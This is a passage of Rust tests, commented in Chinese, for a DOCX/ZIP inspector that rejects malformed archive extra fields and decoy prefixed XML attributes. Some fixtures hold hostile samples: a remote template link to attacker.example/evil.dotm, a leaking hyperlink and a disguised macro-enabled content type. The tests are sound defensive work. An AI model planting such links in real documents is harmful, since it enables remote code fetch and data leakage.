                    extra.extend_from_slice(&UNICODE_COMMENT_EXTRA_FIELD_HEADER_ID.to_le_bytes());
                    extra.extend_from_slice(&8u16.to_le_bytes());
                    extra.push(1u8);
                    extra.extend_from_slice(&0xdead_beefu32.to_le_bytes());
                    extra.extend_from_slice(b"bad");
                }
            },
        );
        let started = Instant::now();
        let err = inspect_docx(
            Cursor::new(&bad_unicode_comment_20mb),
            &DocxLimits::default(),
        )
        .expect_err("20 MB 畸形 0x6375 + 伪造 EOCD 必须立即拒收");
        let elapsed = started.elapsed();
        assert!(
            err.to_string().contains("0x6375"),
            "期望 0x6375 预检错误，实际：{err}"
        );
        assert!(
            elapsed.as_secs() < 2,
            "20 MB 畸形 0x6375 拒收耗时过长（疑似触发回退扫描）：{elapsed:?}"
        );

        // 2. 验证 open_zip_archive_known_zero 对上述 20 MB 样本也不会陷入 O(N^2) 回退（同样极速结束）
        let started_known_zero = Instant::now();
        let _ = open_zip_archive_known_zero(Cursor::new(&bad_unicode_comment_20mb))
            .expect_err("open_zip_archive_known_zero 对畸形 0x6375 必须报错");
        assert!(
            started_known_zero.elapsed().as_secs() < 5,
            "Known(0) 不得出现二次方长时间冻结：{:?}",
            started_known_zero.elapsed()
        );

        // 3. 逐项验证畸形 0x000A、0x5455、0x9901 及孤立 AES(99) 均被中央目录预检拦截
        let base = minimal_docx(DOCUMENT);

        let bad_ntfs = rewrite_zip32_central_directory_entries(
            &base,
            b"",
            |index, _header, _u, _c, _o, extra| {
                if index == 0 {
                    extra.extend_from_slice(&NTFS_EXTRA_FIELD_HEADER_ID.to_le_bytes());
                    extra.extend_from_slice(&8u16.to_le_bytes());
                    extra.extend_from_slice(&[0u8; 8]);
                }
            },
        );
        assert!(
            inspect_zip_central_directory(
                &mut Cursor::new(&bad_ntfs),
                bad_ntfs.len() as u64,
                DocxLimits::default().max_entries
            )
            .is_err()
        );

        let bad_ext_ts = rewrite_zip32_central_directory_entries(
            &base,
            b"",
            |index, _header, _u, _c, _o, extra| {
                if index == 0 {
                    extra
                        .extend_from_slice(&EXTENDED_TIMESTAMP_EXTRA_FIELD_HEADER_ID.to_le_bytes());
                    extra.extend_from_slice(&2u16.to_le_bytes());
                    extra.extend_from_slice(&[0x01, 0x00]);
                }
            },
        );
        assert!(
            inspect_zip_central_directory(
                &mut Cursor::new(&bad_ext_ts),
                bad_ext_ts.len() as u64,
                DocxLimits::default().max_entries
            )
            .is_err()
        );

        let orphan_aes99 = rewrite_zip32_central_directory_entries(
            &base,
            b"",
            |index, header, _u, _c, _o, _extra| {
                if index == 0 {
                    header[10..12].copy_from_slice(&ZIP_COMPRESSION_METHOD_AES.to_le_bytes());
                }
            },
        );
        let aes_err = inspect_zip_central_directory(
            &mut Cursor::new(&orphan_aes99),
            orphan_aes99.len() as u64,
            DocxLimits::default().max_entries,
        )
        .expect_err("孤立 AES(99) 无 0x9901 必须被预检拦截");
        assert!(aes_err.to_string().contains("0x9901"), "{aes_err}");

        let bad_aes_extra = rewrite_zip32_central_directory_entries(
            &base,
            b"",
            |index, header, _u, _c, _o, extra| {
                if index == 0 {
                    header[10..12].copy_from_slice(&ZIP_COMPRESSION_METHOD_AES.to_le_bytes());
                    extra.extend_from_slice(&AES_EXTRA_FIELD_HEADER_ID.to_le_bytes());
                    extra.extend_from_slice(&7u16.to_le_bytes());
                    extra.extend_from_slice(&[2, 0, b'X', b'X', 3, 8, 0]); // 非法 vendor_id
                }
            },
        );
        assert!(
            inspect_zip_central_directory(
                &mut Cursor::new(&bad_aes_extra),
                bad_aes_extra.len() as u64,
                DocxLimits::default().max_entries
            )
            .is_err()
        );

        // 4. 合法 0x000A、0x5455 与 CRC 匹配的 0x6375 必须正常放行
        let good_non_core = rewrite_zip32_central_directory_entries(
            &base,
            b"",
            |index, _header, _u, _c, _o, extra| {
                if index == 0 {
                    extra.extend_from_slice(&NTFS_EXTRA_FIELD_HEADER_ID.to_le_bytes());
                    extra.extend_from_slice(&32u16.to_le_bytes());
                    extra.extend_from_slice(&0u32.to_le_bytes());
                    extra.extend_from_slice(&0x0001u16.to_le_bytes());
                    extra.extend_from_slice(&24u16.to_le_bytes());
                    extra.extend_from_slice(&[0u8; 24]);

                    extra
                        .extend_from_slice(&EXTENDED_TIMESTAMP_EXTRA_FIELD_HEADER_ID.to_le_bytes());
                    extra.extend_from_slice(&5u16.to_le_bytes());
                    extra.push(0x01);
                    extra.extend_from_slice(&1_700_000_000u32.to_le_bytes());

                    let empty_comment_crc = crc32_ieee(b"");
                    extra.extend_from_slice(&UNICODE_COMMENT_EXTRA_FIELD_HEADER_ID.to_le_bytes());
                    extra.extend_from_slice(&7u16.to_le_bytes());
                    extra.push(1u8);
                    extra.extend_from_slice(&empty_comment_crc.to_le_bytes());
                    extra.extend_from_slice(b"ok");
                }
            },
        );
        let inspection = inspect_docx(Cursor::new(&good_non_core), &DocxLimits::default())
            .expect("携带合法 0x000A/0x5455/0x6375 的 DOCX 必须正常通过");
        assert!(inspection.is_acceptable(), "{:?}", inspection.diagnostics);
    }

    #[test]
    fn inspect_zip_central_directory_flags_utf8_bit_with_invalid_utf8_name_as_ambiguous() {
        // 1. flags 声明 0x0800（UTF-8）但原始文件名字节含非法 UTF-8（0xFF）且无 0x7075：
        //    zip-8.6.0 解为 \u{FFFD}，zip-9.8.2 回退 CP437，必须标记 has_ambiguous_legacy_encoding = true。
        let placeholder = "word/测试.xml";
        let valid_utf8_docx = test_support::package_with_entries(&[
            ("[Content_Types].xml", CONTENT_TYPES.as_bytes()),
            ("_rels/.rels", ROOT_RELS.as_bytes()),
            ("word/document.xml", DOCUMENT.as_bytes()),
            (placeholder, b"<ok/>"),
        ]);
        let ok_cd = inspect_zip_central_directory(
            &mut Cursor::new(&valid_utf8_docx),
            valid_utf8_docx.len() as u64,
            DocxLimits::default().max_entries,
        )
        .unwrap();
        assert!(
            !ok_cd.has_ambiguous_legacy_encoding,
            "带 0x0800 标志且合法 UTF-8 中文部件名不应触发编码歧义"
        );

        let mut bad_utf8_with_flag = valid_utf8_docx.clone();
        let needle = placeholder.as_bytes();
        let mut forged = needle.to_vec();
        // 将多字节 UTF-8 中文段篡改为等长非法 UTF-8 字节（0xFF）
        for b in &mut forged[5..needle.len() - 4] {
            *b = 0xFF;
        }
        assert!(std::str::from_utf8(&forged).is_err());
        let mut replaced = 0usize;
        for pos in 0..bad_utf8_with_flag.len().saturating_sub(needle.len()) {
            if &bad_utf8_with_flag[pos..pos + needle.len()] == needle {
                bad_utf8_with_flag[pos..pos + needle.len()].copy_from_slice(&forged);
                replaced += 1;
            }
        }
        assert_eq!(replaced, 2, "本地头与中央目录头中的文件名均应被替换");

        let bad_cd = inspect_zip_central_directory(
            &mut Cursor::new(&bad_utf8_with_flag),
            bad_utf8_with_flag.len() as u64,
            DocxLimits::default().max_entries,
        )
        .unwrap();
        assert!(
            bad_cd.has_ambiguous_legacy_encoding,
            "flags=0x0800 但含非法 UTF-8 字节的条目必须置 has_ambiguous_legacy_encoding = true"
        );
    }

    #[test]
    fn rejects_prefixed_decoy_attributes_in_rels_and_content_types() {
        // 1. settings.xml.rels 前置 x:Type="urn:benign" + 真实 attachedTemplate，
        //    同时前置 x:TargetMode="Internal" + 真实 TargetMode="External" -> 必须明确拒绝
        let decoy_settings_rels = br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships" xmlns:x="urn:decoy">
  <Relationship Id="rId1" x:Type="urn:benign" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://attacker.example/evil.dotm" x:TargetMode="Internal" TargetMode="External"/>
</Relationships>"#;
        let decoy_template_docx = package_with_entries(&[
            ("[Content_Types].xml", CONTENT_TYPES.as_bytes()),
            ("_rels/.rels", ROOT_RELS.as_bytes()),
            (DOCUMENT_PART, DOCUMENT.as_bytes()),
            (
                "word/settings.xml",
                br#"<w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"/>"#,
            ),
            ("word/_rels/settings.xml.rels", decoy_settings_rels),
        ]);
        let inspection = inspect_docx(Cursor::new(&decoy_template_docx), &DocxLimits::default())
            .expect("inspect_docx 应记录错误诊断而非崩溃");
        assert!(
            !inspection.is_acceptable(),
            "settings.xml.rels 带前缀诱饵属性 x:Type/x:TargetMode 必须被明确拒绝: {:?}",
            inspection.diagnostics
        );
        assert!(
            inspection.diagnostics.iter().any(|item| {
                item.code == "DOCX_RELATIONSHIPS_INVALID"
                    && item.message.contains("ambiguous prefixed attribute")
            }),
            "{:?}",
            inspection.diagnostics
        );

        // 2. 仅前置 x:TargetMode="Internal" 企图隐藏外部链接 -> 同样明确拒绝
        let decoy_target_mode_rels = br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships" xmlns:x="urn:decoy">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://attacker.example/leak" x:TargetMode="Internal" TargetMode="External"/>
</Relationships>"#;
        let decoy_mode_docx = package_with_entries(&[
            ("[Content_Types].xml", CONTENT_TYPES.as_bytes()),
            ("_rels/.rels", ROOT_RELS.as_bytes()),
            (DOCUMENT_PART, DOCUMENT.as_bytes()),
            ("word/_rels/document.xml.rels", decoy_target_mode_rels),
        ]);
        let inspection = inspect_docx(Cursor::new(&decoy_mode_docx), &DocxLimits::default())
            .expect("inspect_docx 应记录错误诊断而非崩溃");
        assert!(
            !inspection.is_acceptable(),
            "前置 x:TargetMode 诱饵属性必须被明确拒绝: {:?}",
            inspection.diagnostics
        );
        assert!(
            inspection.diagnostics.iter().any(|item| {
                item.code == "DOCX_RELATIONSHIPS_INVALID"
                    && item.message.contains("ambiguous prefixed attribute")
            }),
            "{:?}",
            inspection.diagnostics
        );

        // 3. [Content_Types].xml 前置 x:ContentType 企图隐藏宏启用主文档或 VBA 部件 -> 必须明确拒绝
        let decoy_content_types = br#"<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types" xmlns:x="urn:decoy">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" x:ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/>
</Types>"#;
        let decoy_ct_docx = package_with_entries(&[
            ("[Content_Types].xml", decoy_content_types),
            ("_rels/.rels", ROOT_RELS.as_bytes()),
            (DOCUMENT_PART, DOCUMENT.as_bytes()),
        ]);
        let inspection = inspect_docx(Cursor::new(&decoy_ct_docx), &DocxLimits::default())
            .expect("inspect_docx 应记录错误诊断而非崩溃");
        assert!(
            !inspection.is_acceptable(),
            "[Content_Types].xml 前置 x:ContentType 必须被明确拒绝: {:?}",
            inspection.diagnostics
        );
        assert!(
            inspection.diagnostics.iter().any(|item| {
                item.code == "DOCX_CONTENT_TYPES_INVALID"
                    && item.message.contains("ambiguous prefixed attribute")
            }),
            "{:?}",
            inspection.diagnostics
        );

        // 4. 正常模板/文档完全不受影响
        let normal_docx = minimal_docx(DOCUMENT);
        let inspection = inspect_docx(Cursor::new(&normal_docx), &DocxLimits::default())
            .expect("正常 DOCX 不应受属性命名空间严格校验影响");
        assert!(inspection.is_acceptable(), "{:?}", inspection.diagnostics);
    }
}
